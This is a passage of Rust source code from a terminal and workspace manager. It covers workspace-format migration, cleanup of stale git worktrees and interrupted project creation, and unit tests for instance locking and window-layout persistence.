        .remove("main_window")
        .unwrap_or_else(|| serde_json::json!({}));
    if !main_window.is_object() {
        main_window = serde_json::json!({});
    }

    // Fold top-level project_widths
    if let Some(widths) = map.remove("project_widths")
        && let Value::Object(mw) = &mut main_window
    {
        mw.entry("project_widths".to_string()).or_insert(widths);
    }

    // Walk projects, strip show_in_overview/is_visible, collect hidden ids
    let mut hidden_ids: Vec<String> = Vec::new();
    if let Some(Value::Array(projects)) = map.get_mut("projects") {
        for p in projects.iter_mut() {
            if let Value::Object(po) = p {
                let show_in_overview = po.remove("show_in_overview").and_then(|v| v.as_bool());
                let is_visible = po.remove("is_visible").and_then(|v| v.as_bool());
                let visible = show_in_overview.or(is_visible).unwrap_or(true);
                if !visible && let Some(id) = po.get("id").and_then(|v| v.as_str()) {
                    hidden_ids.push(id.to_string());
                }
            }
        }
    }
    if !hidden_ids.is_empty()
        && let Value::Object(mw) = &mut main_window
    {
        let entry = mw
            .entry("hidden_project_ids".to_string())
            .or_insert_with(|| Value::Array(Vec::new()));
        if let Value::Array(arr) = entry {
            for id in hidden_ids {
                arr.push(Value::String(id));
            }
        }
    }

    // Walk folders, strip collapsed, build folder_collapsed map
    let mut collapsed_ids: Vec<String> = Vec::new();
    if let Some(Value::Array(folders)) = map.get_mut("folders") {
        for f in folders.iter_mut() {
            if let Value::Object(fo) = f {
                let collapsed = fo
                    .remove("collapsed")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(false);
                if collapsed && let Some(id) = fo.get("id").and_then(|v| v.as_str()) {
                    collapsed_ids.push(id.to_string());
                }
            }
        }
    }
    if !collapsed_ids.is_empty()
        && let Value::Object(mw) = &mut main_window
    {
        let entry = mw
            .entry("folder_collapsed".to_string())
            .or_insert_with(|| Value::Object(serde_json::Map::new()));
        if let Value::Object(fc) = entry {
            for id in collapsed_ids {
                fc.insert(id, Value::Bool(true));
            }
        }
    }

    map.insert("main_window".to_string(), main_window);
}

/// Migrate workspace data from older versions to the current version
pub(crate) fn migrate_workspace(mut data: WorkspaceData) -> WorkspaceData {
    let original_version = data.version;

    // Migration from version 0 (pre-versioning) to version 1
    if data.version == 0 {
        log::info!("Migrating workspace from pre-versioning (v0) to v1");
        data.version = 1;
    }

    // Migration from v1 to v2: the three legacy fields
    // (ProjectData.show_in_overview, FolderData.collapsed, top-level
    // WorkspaceData.project_widths) are folded into main_window *before* this
    // typed step, at the raw-JSON layer in `migrate_legacy_json` (it runs
    // first in `load_workspace`). By the time data reaches here those values
    // already live on main_window, so this step only bumps the version. The
    // legacy_v1_*_does_not_migrate_into_main_window tests pin that the typed
    // step itself does no folding. Future migrations can extend this block.
    if data.version == 1 {
        log::info!("Migrating workspace from v1 to v2");
        data.version = 2;
    }

    // Not a version step: the on-disk format is unchanged (an upstream
    // v0.45 reads it), and once clean this finds nothing. A session in a
    // repository's main checkout used to record, at every turn's end,
    // whatever branch was checked out there as its own work, so every
    // session sharing that checkout showed the same branches and PRs. A branch
    // recorded on two or more of them is no one's in particular: dropped from
    // all of them, with its PRs.
    let dropped = drop_shared_checkout_branches(&mut data.projects);
    if dropped > 0 {
        log::info!("Dropped {dropped} branch records sessions picked up from a shared checkout");
    }

    if original_version != data.version {
        log::info!(
            "Workspace migrated from v{} to v{}",
            original_version,
            data.version
        );
    }

    data
}

/// Drop from every agent session rooted in a repository's main checkout the
/// pushed branches (and the PRs found for them) that another session rooted
/// there also has. Returns how many branch records went.
fn drop_shared_checkout_branches(projects: &mut [ProjectData]) -> usize {
    use std::collections::HashSet;
    // A repository's main checkout: a project of its own, not a worktree and
    // not a session.
    let checkouts: HashSet<String> = projects
        .iter()
        .filter(|p| p.worktree_info.is_none() && !p.is_any_agent_session())
        .map(|p| p.path.clone())
        .collect();
    // (root, repo, branch) → how many sessions rooted there recorded it.
    let mut seen: HashMap<(String, String, String), usize> = HashMap::new();
    for p in projects.iter() {
        if !p.is_any_agent_session() || !checkouts.contains(&p.path) {
            continue;
        }
        let Some(agent) = p.agent.as_ref() else {
            continue;
        };
        for b in &agent.pushed_branches {
            *seen
                .entry((p.path.clone(), b.repo_path.clone(), b.branch.clone()))
                .or_default() += 1;
        }
    }
    let mut dropped = 0;
    for p in projects.iter_mut() {
        if !p.is_any_agent_session() || !checkouts.contains(&p.path) {
            continue;
        }
        let root = p.path.clone();
        let Some(agent) = p.agent.as_mut() else {
            continue;
        };
        let shared = |repo: &str, branch: &str| {
            seen.get(&(root.clone(), repo.to_string(), branch.to_string()))
                .is_some_and(|n| *n > 1)
        };
        let gone: Vec<(String, String)> = agent
            .pushed_branches
            .iter()
            .filter(|b| shared(&b.repo_path, &b.branch))
            .map(|b| (b.repo_path.clone(), b.branch.clone()))
            .collect();
        if gone.is_empty() {
            continue;
        }
        dropped += gone.len();
        agent
            .pushed_branches
            .retain(|b| !gone.contains(&(b.repo_path.clone(), b.branch.clone())));
        agent.tracked_prs.retain(|t| {
            !t.branch
                .as_ref()
                .is_some_and(|branch| gone.contains(&(t.repo_path.clone(), branch.clone())))
        });
    }
    dropped
}

/// Remove stale worktrees and interrupted pending projects whose directories
/// do not exist on disk.
///
/// Ordinary projects remain untouched unless their persisted `is_creating`
/// marker proves that their creation was interrupted.
#[cfg(test)]
pub(crate) fn sync_worktrees(data: &mut WorkspaceData) -> WorktreeSweep {
    sync_worktrees_with_backend_and_shell(data, SessionBackend::None, &ShellType::Default)
}

pub(crate) fn sync_worktrees_with_backend_and_shell(
    data: &mut WorkspaceData,
    backend_preference: SessionBackend,
    global_default_shell: &ShellType,
) -> WorktreeSweep {
    backfill_worktree_checkout_roots(data);

    let stale_ids: Vec<String> = data
        .projects
        .iter()
        .filter(|project| {
            if project.worktree_info.is_some() {
                !worktree_checkout_path(project).exists()
            } else {
                project.is_creating && !interrupted_create_is_usable(project)
            }
        })
        .map(|p| p.id.clone())
        .collect();

    let removed_worktrees: Vec<String> = data
        .projects
        .iter()
        .filter(|project| project.worktree_info.is_some() && stale_ids.contains(&project.id))
        .map(|project| project.name.clone())
        .collect();

    let mut stale_terminal_ids: Vec<TerminalSessionTeardown> = data
        .projects
        .iter()
        .filter(|project| stale_ids.contains(&project.id))
        .flat_map(|project| {
            let mut sessions = Vec::new();
            if let Some(layout) = &project.layout {
                collect_layout_teardowns(
                    layout,
                    project.default_shell.as_ref(),
                    global_default_shell,
                    backend_preference,
                    &mut sessions,
                );
            }
            sessions.extend(
                project
                    .service_terminals
                    .values()
                    .chain(project.hook_terminals.keys())
                    .cloned()
                    .map(TerminalSessionTeardown::host),
            );
            sessions
        })
        .collect();
    stale_terminal_ids.sort_by(|a, b| a.terminal_id.cmp(&b.terminal_id));
    stale_terminal_ids.dedup_by(|a, b| a.terminal_id == b.terminal_id);

    for id in &stale_ids {
        data.projects.retain(|p| p.id != *id);
        data.project_order.retain(|pid| pid != id);
        for folder in &mut data.folders {
            folder.project_ids.retain(|pid| pid != id);
        }
        // A removed worktree stays referenced by its parent otherwise.
        for parent in &mut data.projects {
            parent.worktree_ids.retain(|pid| pid != id);
        }
    }
    if !stale_ids.is_empty() {
        data.scrub_orphan_window_state();
    }

    let retained_terminal_ids: std::collections::HashSet<String> = data
        .projects
        .iter()
        .flat_map(|project| {
            let mut ids = project
                .layout
                .as_ref()
                .map_or_else(Vec::new, LayoutNode::collect_terminal_ids);
            ids.extend(project.service_terminals.values().cloned());
            ids.extend(project.hook_terminals.keys().cloned());
            ids
        })
        .collect();
    stale_terminal_ids.retain(|session| !retained_terminal_ids.contains(&session.terminal_id));

    // Self-heal a project left mid-create by a daemon kill: optimistic create
    // registers the row with layout:None before the checkout, and the finalize
    // (which seeds the layout + spawns the PTY) may not have persisted. If the
    // checkout now exists, seed a terminal and clear the stale marker so startup
    // materialization can finish it.
    //
    // Gated on the persisted `is_creating` marker so a deliberate layout:None
    // bookmark remains untouched.
    for p in data.projects.iter_mut() {
        if !p.is_creating {
            continue;
        }
        if !interrupted_create_is_usable(p) {
            continue;
        }
        if p.layout.is_none() {
            p.layout = Some(LayoutNode::new_terminal());
        }
        p.is_creating = false;
    }

    WorktreeSweep {
        stale_terminal_ids,
        removed_worktrees,
    }
}

/// Whether what an interrupted create left on disk is worth keeping.
///
/// A worktree checkout only has to exist — `git worktree add` either produces
/// one or does not. A clone is weaker: killed mid-fetch it leaves the target
/// directory behind with an unborn HEAD, so existence alone would promote a
/// repo containing no files to a normal-looking project. Demand a finished
/// checkout there.
///
/// Both callers below must agree: the stale sweep removes the row when this is
/// false, and the self-heal finishes it when true. Split them and a half-clone
/// is neither removed nor finished — it stays marked creating forever, which is
/// the "stuck on cloning" state this recovery exists to prevent.
fn interrupted_create_is_usable(project: &ProjectData) -> bool {
    if project.worktree_info.is_some() {
        return worktree_checkout_path(project).exists();
    }
    let path = Path::new(&project.path);
    path.exists() && okena_git::is_complete_checkout(path)
}

/// Recover the checkout root of worktree rows written while it was not
/// persisted, so a monorepo worktree is no longer judged by its package
/// subdirectory. Rows whose root cannot be established keep the old fallback.
fn backfill_worktree_checkout_roots(data: &mut WorkspaceData) {
    let occupied: Vec<String> = data
        .projects
        .iter()
        .map(|project| project.path.clone())
        .collect();
    let mut registries: HashMap<String, Vec<PathBuf>> = HashMap::new();
    let mut resolved: Vec<(usize, String)> = Vec::new();

    for (index, project) in data.projects.iter().enumerate() {
        let Some(metadata) = project.worktree_info.as_ref() else {
            continue;
        };
        if !metadata.worktree_path.is_empty() {
            continue;
        }
        let repo = data
            .projects
            .iter()
            .find(|candidate| candidate.id == metadata.parent_project_id)
            .map_or(metadata.main_repo_path.as_str(), |parent| {
                parent.path.as_str()
            });
        if repo.is_empty() {
            continue;
        }
        // Read the registry strictly: a repo that cannot be read looks exactly
        // like a repo with no worktrees, and the row would quietly keep its old
        // path as if the question had been asked and answered.
        let registered = registries.entry(repo.to_string()).or_insert_with(|| {
            okena_git::try_list_linked_worktree_paths(Path::new(repo)).unwrap_or_else(|error| {
                log::warn!(
                    "checkout-root backfill: {error}; worktree rows under it keep their stored path"
                );
                Vec::new()
            })
        });
        let Some(root) = registered_checkout_root(registered, Path::new(&project.path)) else {
            continue;
        };
        // Another project's own directory is never this row's checkout root.
        // Adopting it is how a deleted checkout nested inside a live worktree
        // would inherit its neighbour's existence and stop being swept.
        let root_identity = path_identity(root);
        if occupied
            .iter()
            .enumerate()
            .any(|(other, path)| other != index && path_identity(Path::new(path)) == root_identity)
        {
            continue;
        }
        resolved.push((index, root.to_string_lossy().into_owned()));
    }

    for (index, root) in resolved {
        if let Some(metadata) = data.projects[index].worktree_info.as_mut() {
            metadata.worktree_path = root;
        }
    }
}

/// The registered worktree a project sits in: the deepest checkout Git lists
/// for the parent repo that contains it. A nested checkout and a submodule both
/// carry a `.git` pointer file, so only Git's registry tells them apart.
///
/// Matched by filesystem identity, not by spelling: `git worktree add` records
/// the checkout canonically, so a repo reached through a symlinked ancestor —
/// every path under macOS's `/var`, and any user whose checkouts sit behind a
/// symlink — is registered as `/private/var/…` while the project row keeps the
/// `/var/…` it was created with. A lexical prefix test finds no match there and
/// the caller cannot tell that from "not in a worktree at all".
///
/// The answer is returned as a slice of `project_path` rather than the
/// registry's own spelling, because everything downstream compares it against
/// other project paths, which are stored the way the user gave them.
fn registered_checkout_root<'a>(
    registered: &[PathBuf],
    project_path: &'a Path,
) -> Option<&'a Path> {
    if registered.is_empty() {
        return None;
    }
    let roots: Vec<PathBuf> = registered.iter().map(|root| path_identity(root)).collect();
    // `ancestors` walks deepest first, so the first hit is the innermost
    // checkout containing the project.
    project_path
        .ancestors()
        .find(|ancestor| roots.contains(&path_identity(ancestor)))
}

/// The directory a worktree project actually checks out into: its recorded
/// checkout root, falling back to the project path for rows old enough to have
/// none (correct unless the project is a subdirectory of the checkout).
pub fn worktree_checkout_path(project: &ProjectData) -> &Path {
    let path = project
        .worktree_info
        .as_ref()
        .map(|metadata| metadata.worktree_path.as_str())
        .filter(|path| !path.is_empty())
        .unwrap_or(project.path.as_str());
    Path::new(path)
}

fn collect_layout_teardowns(
    layout: &LayoutNode,
    project_default_shell: Option<&ShellType>,
    global_default_shell: &ShellType,
    backend_preference: SessionBackend,
    sessions: &mut Vec<TerminalSessionTeardown>,
) {
    match layout {
        LayoutNode::Terminal {
            terminal_id: Some(terminal_id),
            shell_type,
            ..
        } => sessions.push(TerminalSessionTeardown {
            terminal_id: terminal_id.clone(),
            route: teardown_route(
                shell_type,
                project_default_shell,
                global_default_shell,
                backend_preference,
            ),
        }),
        LayoutNode::Terminal { .. } => {}
        LayoutNode::Split { children, .. } | LayoutNode::Tabs { children, .. } => {
            for child in children {
                collect_layout_teardowns(
                    child,
                    project_default_shell,
                    global_default_shell,
                    backend_preference,
                    sessions,
                );
            }
        }
    }
}

pub(crate) fn teardown_route(
    shell: &ShellType,
    project_default_shell: Option<&ShellType>,
    global_default_shell: &ShellType,
    backend_preference: SessionBackend,
) -> TerminalTeardownRoute {
    #[cfg(windows)]
    if let ShellType::Wsl { distro } = shell
        .clone()
        .resolve_default(project_default_shell, global_default_shell)
    {
        return TerminalTeardownRoute::Wsl {
            backend: okena_terminal::session_backend::resolve_for_wsl(
                distro.as_deref(),
                backend_preference,
            ),
            distro,
        };
    }
    #[cfg(not(windows))]
    let _ = (
        shell,
        project_default_shell,
        global_default_shell,
        backend_preference,
    );
    TerminalTeardownRoute::Host
}

/// Create a default workspace with one project
pub fn default_workspace() -> WorkspaceData {
    let project_id = uuid::Uuid::new_v4().to_string();
    let home_dir = dirs::home_dir()
        .map(|p| p.to_string_lossy().to_string())
        .unwrap_or_else(|| "/".to_string());

    WorkspaceData {
        version: WORKSPACE_VERSION,
        agent_session_history: Default::default(),
        dismissed_worktree_paths: Vec::new(),
        projects: vec![ProjectData {
            worktree_ports: Vec::new(),
            worktree_setup: Default::default(),
            id: project_id.clone(),
            name: "Default".to_string(),
            path: home_dir,
            space_id: okena_core::spaces::DEFAULT_SPACE_ID.to_string(),
            layout: Some(LayoutNode::new_terminal()),
            terminal_names: HashMap::new(),
            status: None,
            hidden_terminals: HashMap::new(),
            worktree_info: None,
            worktree_ids: Vec::new(),
            task_ref: None,
            also_tasks: Vec::new(),
            repo_ids: Vec::new(),
            started_by: None,
            spec_change: None,
            knowledge_root: None,
            project_scan: None,
            task_draft: None,
            custom_session: None,
            agent_purpose: None,
            context_projects: Vec::new(),
            closed_at: None,
            agent_usage: None,
            agent: None,
            folder_color: FolderColor::default(),
            hooks: super::settings::HooksConfig::default(),
            connection_id: None,
            service_terminals: HashMap::new(),
            agent_sessions: HashMap::new(),
            default_shell: None,
            hook_terminals: HashMap::new(),
            pinned: false,
            last_activity_at: None,
            is_creating: false,
            is_closing: false,
            creating_progress: None,
            verification_runs: Vec::new(),
        }],
        project_order: vec![project_id],
        service_panel_heights: HashMap::new(),
        hook_panel_heights: HashMap::new(),
        folders: Vec::new(),
        main_window: WindowState::default(),
        extra_windows: Vec::new(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::state::{FolderData, SidebarTreeState, SplitDirection};

    fn test_lock_path() -> PathBuf {
        std::env::temp_dir().join(format!("okena-lock-test-{}", uuid::Uuid::new_v4()))
    }

    #[test]
    fn instance_lock_is_exclusive_and_reacquirable() {
        let path = test_lock_path();
        let first = acquire_instance_lock_at(path.clone()).expect("first lock");
        let error = match acquire_instance_lock_at(path.clone()) {
            Ok(_) => panic!("second lock must fail"),
            Err(error) => error,
        };
        assert!(error.to_string().contains("Another Okena instance"));

        #[cfg(windows)]
        let observer = File::open(&path).expect("concurrent observer opens lock file");
        drop(first);
        #[cfg(not(windows))]
        assert!(!path.exists(), "owner removes its lock file");
        #[cfg(windows)]
        assert!(
            std::fs::read(&path)
                .expect("owner record is readable")
                .is_empty()
        );

        let second = acquire_instance_lock_at(path.clone()).expect("lock after release");
        drop(second);
        #[cfg(not(windows))]
        assert!(!path.exists());
        #[cfg(windows)]
        {
            assert!(
                std::fs::read(&path)
                    .expect("owner record is readable")
                    .is_empty()
            );
            drop(observer);
            std::fs::remove_file(path).expect("remove test lock file");
        }
    }

    #[test]
    fn instance_lock_pid_accepts_legacy_and_owned_formats() {
        assert_eq!(instance_lock_pid("1234"), Some(1234));
        assert_eq!(instance_lock_pid("1234:owner-token"), Some(1234));
        assert_eq!(instance_lock_pid("invalid"), None);
    }

    #[test]
    fn client_window_layout_round_trips() {
        let mut extra = WindowState::default();
        extra
            .hidden_project_ids
            .insert("remote:local-daemon:p1".to_string());
        extra.os_bounds = Some(crate::state::WindowBounds {
            origin_x: 100.0,
            origin_y: 200.0,
            width: 1280.0,
            height: 720.0,
        });
        let project_layout = LayoutNode::Terminal {
            terminal_id: Some("remote:local-daemon:t1".to_string()),
            start_page: None,
            pending_agent_resume: None,
            minimized: true,
            detached: false,
            shell_type: Default::default(),
            zoom_level: 1.25,
            agent: false,
        };
        let layout = ClientWindowLayout {
            version: WINDOW_LAYOUT_VERSION,
            main_window: WindowState::default(),
            extra_windows: vec![extra],
            project_layouts: HashMap::from([(
                "remote:local-daemon:p1".to_string(),
                project_layout.clone(),
            )]),
            service_panel_heights: HashMap::from([("remote:local-daemon:p1".to_string(), 240.0)]),
            hook_panel_heights: HashMap::from([("remote:local-daemon:p1".to_string(), 180.0)]),
        };
        let json = serde_json::to_string(&layout).unwrap();
        let parsed: ClientWindowLayout = serde_json::from_str(&json).unwrap();
        assert_eq!(parsed.version, WINDOW_LAYOUT_VERSION);
        assert_eq!(parsed.extra_windows.len(), 1);
        let b = parsed.extra_windows[0].os_bounds.unwrap();
        assert_eq!(b.width, 1280.0);
        assert!(
            parsed.extra_windows[0]
                .hidden_project_ids
                .contains("remote:local-daemon:p1")
        );
        assert_eq!(
            parsed.project_layouts.get("remote:local-daemon:p1"),
            Some(&project_layout)
        );
        assert_eq!(
            parsed.service_panel_heights.get("remote:local-daemon:p1"),
            Some(&240.0)
        );
        assert_eq!(
            parsed.hook_panel_heights.get("remote:local-daemon:p1"),
            Some(&180.0)
        );

        // An empty/absent file shape parses to defaults.
        let empty: ClientWindowLayout = serde_json::from_str("{}").unwrap();
        assert_eq!(empty.version, 0);
        assert!(empty.extra_windows.is_empty());
    }

    #[test]
    fn migrate_window_layout_preserves_visibility() {
        // Migration is NON-DESTRUCTIVE: an old (v1) layout keeps its per-window
        // hidden sets + folder filters and is merely stamped to the current
        // version. Wiping them on upgrade was the regression this guards against
        // (most users legitimately hide most projects per window).
        let mut main = WindowState::default();
        main.hidden_project_ids
            .insert("remote:local-daemon:p1".to_string());
        main.folder_filter = Some("f1".to_string());
        let mut extra = WindowState::default();
        extra
            .hidden_project_ids
            .insert("remote:local-daemon:p2".to_string());
        let mut layout = ClientWindowLayout {
            version: 1,
            main_window: main,
            extra_windows: vec![extra],
            ..Default::default()
        };

        migrate_window_layout(&mut layout);

        assert_eq!(layout.version, WINDOW_LAYOUT_VERSION);
        assert!(
            layout
                .main_window
                .hidden_project_ids
                .contains("remote:local-daemon:p1")
        );
        assert_eq!(
            layout.main_window.folder_filter.as_deref(),
            Some("remote:local-daemon:f1"),
        );
        assert!(
            layout.extra_windows[0]
                .hidden_project_ids
                .contains("remote:local-daemon:p2")
        );

        // A current-version layout is likewise left untouched.
        let mut keep = WindowState::default();
        keep.hidden_project_ids
            .insert("remote:local-daemon:p3".to_string());
        let mut current = ClientWindowLayout {
            version: WINDOW_LAYOUT_VERSION,
            main_window: keep,
            extra_windows: vec![],
            ..Default::default()
        };
        migrate_window_layout(&mut current);
        assert!(
            current
                .main_window
                .hidden_project_ids
                .contains("remote:local-daemon:p3")
        );
    }

    #[test]
    fn migrate_window_layout_prefixes_legacy_local_refs_for_daemon_mirror() {
        let mut main = WindowState::default();
        main.hidden_project_ids.insert("p1".to_string());
        main.project_widths.insert("p2".to_string(), 0.4);
        main.folder_filter = Some("f1".to_string());
        main.folder_collapsed.insert("f2".to_string(), true);
        main.sidebar_tree.set_project_expanded("p1", true);
        main.sidebar_tree.collapsed_worktrees.insert("p2".into());
        main.sidebar_tree
            .collapsed_terminals
            .insert("remote:server:p3".into());
        main.hidden_project_ids
            .insert("remote:server:p3".to_string());
        let mut layout = ClientWindowLayout {
            version: 1,
            main_window: main,
            extra_windows: Vec::new(),
            project_layouts: HashMap::from([(
                "p1".to_string(),
                LayoutNode::Terminal {
                    terminal_id: Some("t1".to_string()),
                    start_page: None,
                    pending_agent_resume: None,
                    minimized: true,
                    detached: false,
                    shell_type: Default::default(),
                    zoom_level: 1.5,
                    agent: false,
                },
            )]),
            service_panel_heights: HashMap::from([("p1".to_string(), 200.0)]),
            hook_panel_heights: HashMap::from([("p1".to_string(), 160.0)]),
        };

        migrate_window_layout(&mut layout);

        assert!(
            layout
                .main_window
                .hidden_project_ids
                .contains("remote:local-daemon:p1")
        );
        assert!(
            layout
                .main_window
                .hidden_project_ids
                .contains("remote:server:p3")
        );
        assert!(!layout.main_window.hidden_project_ids.contains("p1"));
        assert_eq!(
            layout
                .main_window
                .project_widths
                .get("remote:local-daemon:p2")
                .copied(),
            Some(0.4),
        );
        assert_eq!(
            layout.main_window.folder_filter.as_deref(),
            Some("remote:local-daemon:f1"),
        );
        assert_eq!(
            layout
                .main_window
                .folder_collapsed
                .get("remote:local-daemon:f2")
                .copied(),
            Some(true),
        );
        let tree = &layout.main_window.sidebar_tree;
        assert_eq!(
            tree.expanded_projects,
            std::collections::HashSet::from(["remote:local-daemon:p1".into()])
        );
        assert_eq!(
            tree.collapsed_worktrees,
            std::collections::HashSet::from(["remote:local-daemon:p2".into()])
        );
        assert_eq!(
            tree.collapsed_terminals,
            std::collections::HashSet::from(["remote:server:p3".into()])
        );
        let restored = layout
            .project_layouts
            .get("remote:local-daemon:p1")
            .expect("prefixed project layout");
        assert_eq!(
            restored.collect_terminal_ids(),
            vec!["remote:local-daemon:t1"]
        );
        assert_eq!(
            layout.service_panel_heights.get("remote:local-daemon:p1"),
            Some(&200.0)
        );
        assert_eq!(
            layout.hook_panel_heights.get("remote:local-daemon:p1"),
            Some(&160.0)
        );
    }

    fn test_window_layout_path() -> PathBuf {
        std::env::temp_dir().join(format!(
            "okena-window-layout-test-{}.json",
            uuid::Uuid::new_v4()
        ))
    }

    #[test]
    fn valid_window_layout_with_no_extras_is_authoritative() {
        let path = test_window_layout_path();
        let layout = ClientWindowLayout {
            version: WINDOW_LAYOUT_VERSION,
            ..Default::default()
        };
        std::fs::write(&path, serde_json::to_string(&layout).unwrap()).unwrap();

        let loaded = load_window_layout_at(&path, || {
            panic!("legacy workspace must not be loaded when the client file exists")
        })
        .unwrap();

        let _ = std::fs::remove_file(path);
        assert!(loaded.extra_windows.is_empty());
    }

    #[test]
    fn valid_empty_window_visibility_is_authoritative() {
        let path = test_window_layout_path();
        let extra = WindowState::default();
        let extra_id = extra.id;
        let layout = ClientWindowLayout {
            version: WINDOW_LAYOUT_VERSION,
            extra_windows: vec![extra],
            ..Default::default()
        };
        std::fs::write(&path, serde_json::to_string(&layout).unwrap()).unwrap();

        let loaded = load_window_layout_at(&path, || {
            panic!("legacy workspace must not fill an explicit empty visibility set")
        })
        .unwrap();

        let _ = std::fs::remove_file(path);
        assert_eq!(loaded.extra_windows.len(), 1);
        assert_eq!(loaded.extra_windows[0].id, extra_id);
        assert!(loaded.extra_windows[0].hidden_project_ids.is_empty());
    }

    #[test]
    fn v2_migration_restores_project_presentation_without_overwriting_client_state() {
        let path = test_window_layout_path();
        let mut client_extra = WindowState::default();
        client_extra
            .hidden_project_ids
            .insert("remote:local-daemon:client-hidden".to_string());
        let extra_id = client_extra.id;
        let client_project_layout = LayoutNode::Tabs {
            children: vec![LayoutNode::new_terminal()],
            active_tab: 0,
        };
        let client = ClientWindowLayout {
            version: 2,
            extra_windows: vec![client_extra],
            project_layouts: HashMap::from([(
                "remote:local-daemon:p1".to_string(),
                client_project_layout.clone(),
            )]),
            ..Default::default()
        };
        std::fs::write(&path, serde_json::to_string(&client).unwrap()).unwrap();

        let mut legacy_extra = WindowState {
            id: extra_id,
            ..Default::default()
        };
        legacy_extra
            .hidden_project_ids
            .insert("remote:local-daemon:workspace-hidden".to_string());
        let legacy_project_layout = LayoutNode::new_terminal();
        let legacy = ClientWindowLayout {
            version: WINDOW_LAYOUT_VERSION,
            extra_windows: vec![legacy_extra],
            project_layouts: HashMap::from([
                (
                    "remote:local-daemon:p1".to_string(),
                    legacy_project_layout.clone(),
                ),
                (
                    "remote:local-daemon:p2".to_string(),
                    legacy_project_layout.clone(),
                ),
            ]),
            service_panel_heights: HashMap::from([("remote:local-daemon:p1".to_string(), 240.0)]),
            hook_panel_heights: HashMap::from([("remote:local-daemon:p1".to_string(), 180.0)]),
            ..Default::default()
        };

        let loaded = load_window_layout_at(&path, || Some(legacy)).unwrap();

        let _ = std::fs::remove_file(path);
        assert_eq!(loaded.extra_windows.len(), 1);
        assert!(
            loaded.extra_windows[0]
                .hidden_project_ids
                .contains("remote:local-daemon:client-hidden")
        );
        assert!(
            !loaded.extra_windows[0]
                .hidden_project_ids
                .contains("remote:local-daemon:workspace-hidden")
        );
        assert_eq!(
            loaded.project_layouts.get("remote:local-daemon:p1"),
            Some(&client_project_layout)
        );
        assert_eq!(
            loaded.project_layouts.get("remote:local-daemon:p2"),
            Some(&legacy_project_layout)
        );
        assert_eq!(
            loaded.service_panel_heights.get("remote:local-daemon:p1"),
            Some(&240.0)
        );
        assert_eq!(
            loaded.hook_panel_heights.get("remote:local-daemon:p1"),
            Some(&180.0)
        );
    }

    // Written by the v0.45.0 encoders. A failing comparison means the on-disk
    // format changed: confirm the change is intended before regenerating.
    const V0_45_WINDOW_LAYOUT: &str = include_str!("../tests/fixtures/v0.45.0/window-layout.json");
    const V0_45_WORKSPACE: &str = include_str!("../tests/fixtures/v0.45.0/workspace.json");

    /// Fields this fork writes that v0.45.0 did not: a project's or folder's
    /// space, and each window's agents overview. Everything else must come
    /// back exactly as v0.45.0 wrote it.
    const FORK_ADDED_KEYS: &[&str] = &[
        "space_id",
        "agent_sort_mode",
        "agent_layout",
        "agents_show_info",
        "projects_show_info",
        "projects_show_agents",
        "agents_overview",
    ];

    /// `saved` keeps every key and value of `fixture`; the only keys it adds
    /// are the fork's own ([`FORK_ADDED_KEYS`]).
    fn assert_same_json(saved: &str, fixture: &str) {
        let saved: serde_json::Value = serde_json::from_str(saved).unwrap();
        let fixture: serde_json::Value = serde_json::from_str(fixture).unwrap();
        assert_eq!(without_fork_keys(saved), fixture);
    }

    fn without_fork_keys(value: serde_json::Value) -> serde_json::Value {
        use serde_json::Value;
        match value {
            Value::Object(map) => Value::Object(
                map.into_iter()
                    .filter(|(key, _)| !FORK_ADDED_KEYS.contains(&key.as_str()))
                    .map(|(key, value)| (key, without_fork_keys(value)))
                    .collect(),
            ),
            Value::Array(items) => Value::Array(items.into_iter().map(without_fork_keys).collect()),
            other => other,
        }
    }

    #[test]
    fn v0_45_window_layout_loads_and_saves_unchanged() {
        let path = test_window_layout_path();
        std::fs::write(&path, V0_45_WINDOW_LAYOUT).unwrap();

        let loaded = load_window_layout_at(&path, || {
            panic!("legacy workspace must not be loaded when the client file exists")
        })
        .unwrap();

        let _ = std::fs::remove_file(path);
        // An empty tree is the sidebar default: projects collapsed, worktree
        // and Terminals groups expanded.
        for window in std::iter::once(&loaded.main_window).chain(&loaded.extra_windows) {
            assert_eq!(window.sidebar_tree, SidebarTreeState::default());
        }
        assert_same_json(
            &serde_json::to_string_pretty(&loaded).unwrap(),
            V0_45_WINDOW_LAYOUT,
        );
    }

    #[test]
    fn v0_45_workspace_loads_and_saves_unchanged() {
        let content = migrate_legacy_json(V0_45_WORKSPACE).unwrap();
        let loaded = migrate_workspace(serde_json::from_str(&content).unwrap());

        for window in std::iter::once(&loaded.main_window).chain(&loaded.extra_windows) {
            assert_eq!(window.sidebar_tree, SidebarTreeState::default());
        }
        assert_same_json(&encode_workspace(&loaded).unwrap(), V0_45_WORKSPACE);
    }

    #[test]
    fn missing_window_layout_uses_workspace_migration() {
        let path = test_window_layout_path();
        let mut legacy = ClientWindowLayout::default();
        legacy
            .main_window
            .hidden_project_ids
            .insert("remote:local-daemon:old".to_string());

        let loaded = load_window_layout_at(&path, || Some(legacy)).unwrap();

        assert!(
            loaded
                .main_window
                .hidden_project_ids
                .contains("remote:local-daemon:old")
        );
    }

    #[test]
    fn corrupt_window_layout_does_not_restore_stale_workspace_state() {
        let path = test_window_layout_path();
        std::fs::write(&path, "{").unwrap();

        let loaded = load_window_layout_at(&path, || {
            panic!("legacy workspace must not replace a corrupt client file")
        });

        let _ = std::fs::remove_file(path);
        assert!(loaded.is_none());
    }

    fn make_project(id: &str) -> ProjectData {
        ProjectData {
            worktree_ports: Vec::new(),
            worktree_setup: Default::default(),
            space_id: okena_core::spaces::default_space_id(),
            id: id.to_string(),
            name: format!("Project {}", id),
            path: "/tmp/test".to_string(),
            layout: Some(LayoutNode::new_terminal()),
            terminal_names: HashMap::new(),
            status: None,
            hidden_terminals: HashMap::new(),
            worktree_info: None,
            worktree_ids: Vec::new(),
            task_ref: None,
            also_tasks: Vec::new(),
            repo_ids: Vec::new(),
            started_by: None,
            spec_change: None,
            knowledge_root: None,
            project_scan: None,
            task_draft: None,
            custom_session: None,
            agent_purpose: None,
            context_projects: Vec::new(),
            closed_at: None,
            agent_usage: None,
            agent: None,
            folder_color: FolderColor::default(),
            hooks: super::super::settings::HooksConfig::default(),
            connection_id: None,
            service_terminals: HashMap::new(),
            agent_sessions: HashMap::new(),
            default_shell: None,
            hook_terminals: HashMap::new(),
            pinned: false,
            last_activity_at: None,
            is_creating: false,
            is_closing: false,
            creating_progress: None,
            verification_runs: Vec::new(),
        }
    }

    fn make_workspace(
        projects: Vec<ProjectData>,
        order: Vec<&str>,
